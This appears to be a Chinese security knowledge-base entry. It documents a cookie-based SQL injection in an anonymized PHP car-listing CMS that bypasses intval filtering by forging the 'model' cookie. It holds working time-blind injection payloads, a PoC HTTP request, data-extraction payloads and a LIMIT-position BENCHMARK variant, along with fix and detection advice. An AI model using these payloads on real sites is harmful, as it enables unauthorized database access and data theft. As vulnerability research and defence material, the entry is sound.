---
id: web-generic-sqli-cookie-param-store-forged-cookie-intval-bypass
title: 参数经 intval 写入 Cookie 再从 Cookie 读回拼接：手工伪造 Cookie 跳过入口过滤的前台 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: cookie-param-store-forged-cookie-intval-bypass
tags:
- sqli
- php
- cookie
- intval-bypass
- forgery
- time-based
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1430
  verified_at: '2026-12-20T15:24:18+08:00'
  notes: 已对照原文核对：参数经 intval 写入 Cookie 后由 index/2s.php 从 $_COOKIE['model'] 裸拼 WHERE，伪造 Cookie 时间盲注 10,032ms 与原文截图一致；产品名/域名/表前缀已匿名；未实测。
url: /docs/web/generic/sqli/web-generic-sqli-cookie-param-store-forged-cookie-intval-bypass/
draft: false
kb_aliases:
- Cookie 注入绕过 intval
- 伪造 Cookie 绕过参数过滤
- 参数存 Cookie 再取值注入
- Cookie 未初始化注入
- GET→Cookie→SQL 注入
---

## 一句话结论

某 PHP 汽车资讯/二手车整站程序把「所有 GET/POST 参数先解析处理、再写入 Cookie，后续从 `$_COOKIE` 取值」当作公共机制：数字型参数（如 `c=m_41` 解析出的车型）写入 Cookie 前做了 `intval()`，但读取 `$_COOKIE['model']` 时不再校验，直接裸拼进 `WHERE ... and p_model = <cookie>`；由于 Cookie 完全由客户端决定，攻击者抓包后直接伪造 `Cookie: model=1000 and (select * from (select(sleep(5)))zxcv)` 即可跳过「GET→Cookie」阶段的 intval 处理，把任意 SQL 片段拼进 WHERE 形成前台 SQL 注入（时间盲注实测响应约 10 秒）。

## 原理

- **参数流（入口归一化）**：程序把形如 `c=m_41`（下划线前为类型：`p_`=price、`a_`=age、`m_`=model，下划线后为数值）的 GET/POST 参数解析后写 Cookie：`setMyCookie("model", intval($arr_c[1]), time() + COOKIETIME)`。这是该 CMS 的公共约定——参数都先落到 Cookie，后续逻辑统一从 `$_COOKIE` 取值。
- **取值拼接（漏洞点）**：`index/2s.php` 第 190 行 `if (isset($_COOKIE['model']) and $_COOKIE['model']<>0) { $where .= " and p_model = ".$_COOKIE['model']; }`——无引号、无 intval、无转义的裸拼接；`$where` 随后进入 `Page()` 分页类，先拼 `SELECT count(*) as row_num FROM $tbname WHERE $where`，再拼取列表的 `SELECT $field FROM $tbname WHERE $where ... LIMIT $start,$this->page_size`。
- **为什么 intval 拦不住**：正规「GET→Cookie」路径上的数值确实被 `intval()` 过（`c=m_41` 只会写入 41），但服务端读取 Cookie 时并不校验它是不是自己刚写入、是否经过处理——Cookie 无签名、无服务端状态绑定、读时也不再 intval。攻击者手工替换/新增一个 Cookie 值，就绕过了入口那一段 intval 处理。
- **为什么延时翻倍**：同一次请求里 `$where` 先被 `count(*)` 查询使用、再被列表查询使用，`sleep(5)` 执行两次，截图响应 10,032 ms。
- **排查面**：凡是「intval 写入 Cookie → 读 `$_COOKIE` 直拼 SQL」的数字型参数都可能中招；同文 `pagenum` 同样存入 Cookie 后再从 `$_COOKIE['pagenum']` 取回，作为 `Page()` 的 `$page_size` 拼进 `LIMIT $start,$this->page_size`，是同一机制的 LIMIT 位置变体。

## 触发条件

- 应用把请求参数经处理后写入 Cookie，并在后续逻辑（或后续请求）中从 `$_COOKIE[...]` 取值使用。
- 读取 Cookie 时不重新做类型转换、白名单或签名校验（Cookie 值未初始化、未签验）。
- Cookie 值被无引号地拼进数字型 SQL 上下文。
- 攻击者可自行构造 Cookie 头（Burp/curl 即可）；目标无 WAF 拦截 `sleep`/子查询。

## 利用步骤

1. 抓正常请求：`GET /?m=2s&c=m_41`，响应头出现 `Set-Cookie: model=41`，确认 `c=<type>_<num>` 参数经 intval 后写入 Cookie `model`。
2. 审计/定位读取点：`$_COOKIE['model']` 被拼进 `$where .= " and p_model = ".$_COOKIE['model']`，`$where` 进入 `Page()` 的 count 查询与列表查询。
3. 伪造 Cookie：请求不再带 `c=` 参数（避免被 `setMyCookie` 覆盖），只在 `Cookie` 头里手工加 `model=1000 and (select * from (select(sleep(5)))zxcv)`。
4. 观察响应时间：约 10 秒（两次查询各 `sleep(5)`）即确认注入成立。
5. 换条件做时间盲注逐位提取数据，如 `model=1 and if(ascii(substr(user(),1,1))>114,sleep(5),0)`。
6. 若某入口必先 `setMyCookie` 覆盖同名 Cookie，换不触发写 Cookie 的入口，或先构造不会被覆盖的 Cookie 名对应参数。

## PoC

步骤 1：正常写入 Cookie（GET → intval → Cookie）

```http
GET /?m=2s&c=m_41 HTTP/1.1
Host: 127.0.0.1

HTTP/1.1 200 OK
Set-Cookie: model=41; expires=...; Max-Age=3600
```

步骤 2：直接伪造 Cookie 绕过 intval（时间盲注确认）

```http
GET /?m=2s HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=<sess>; order=1; pagenum=32; showtype=pic; city=0; model=1000 and (select * from (select(sleep(5)))zxcv)

HTTP/1.1 200 OK   ← 响应 10,032 ms
```

拼接出的 WHERE：`... AND p_model = 1000 and (select * from (select(sleep(5)))zxcv)`。子查询 `(select * from (select(sleep(5)))zxcv)` 恒返回一行，保证布尔结果合法。

## 变体与关联

- 变体：`price`（`p_`）、`age`（`a_`）等所有「入口 intval → 写 Cookie → 读取直拼」的参数；替换 Cookie 名并保持 SQL 片段合法即可。
- 同源变体（LIMIT 位置）：`pagenum` 用 `setMyCookie("pagenum", $_GET['pagenum'])` 原样入 Cookie，读回后作为 `Page($tbname, $where, '*', $_COOKIE['pagenum'], $orderby)` 的 `$page_size` 拼成 `LIMIT $start,$this->page_size`；页面无报错回显，用 MySQL `PROCEDURE analyse` 时间盲注：`pagenum=1 PROCEDURE analyse((extractvalue(rand(),concat(0x3a,(IF(ascii(MID(user(),1,1))=114, BENCHMARK(6000000,SHA1(1)),1))))),1)`。该 LIMIT 位置 PROCEDURE ANALYSE 手法已由 [[web-generic-sqli-mysql-limit-procedure-analyse]] 覆盖。
- 关联：[[web-generic-sqli-http-header-injection]]（Cookie 作为注入点的一般性思路）；[[web-generic-sqli-yunyecms-cookie-userid-forgery-frontend-injection]]、[[web-generic-sqli-zzcms-ajax-zs-cookie-pxzs-orderby]]、[[web-generic-sqli-zzcms-ask-cookie-union-option]]（其他 CMS 中 Cookie 值直拼 SQL 的实例）。
- 边界：读取 Cookie 后做 intval/参数化查询/签名校验即失效；若所有可达入口都会先 `setMyCookie` 覆盖同名 Cookie（如必带 `c=`），需绕开该入口再伪造。

## 检测与防御

- 修复：读 Cookie 后按类型强转再入 SQL（`intval($_COOKIE['model'])`）或改用参数化查询；不要依赖「入口过滤过就安全」——Cookie 是客户端可写数据。
- 加固：Cookie 参数加 HMAC 签名或与服务端 session 绑定；WAF 检查 Cookie 中的 `sleep`、子查询、`select`、`and` 等 SQL 特征。
- 检测：无 `c=`/`p_`/`a_` 参数却带 `model`/`price`/`age` Cookie 的请求；Cookie 值含括号或 SQL 关键字；响应耗时异常变长（秒级，且约为 sleep 值的两倍）。
- 运营：代码审计时把所有 `$_COOKIE[...]` 进入 SQL 拼接的位置与 `$_GET/$_POST` 同等视为不可信输入。
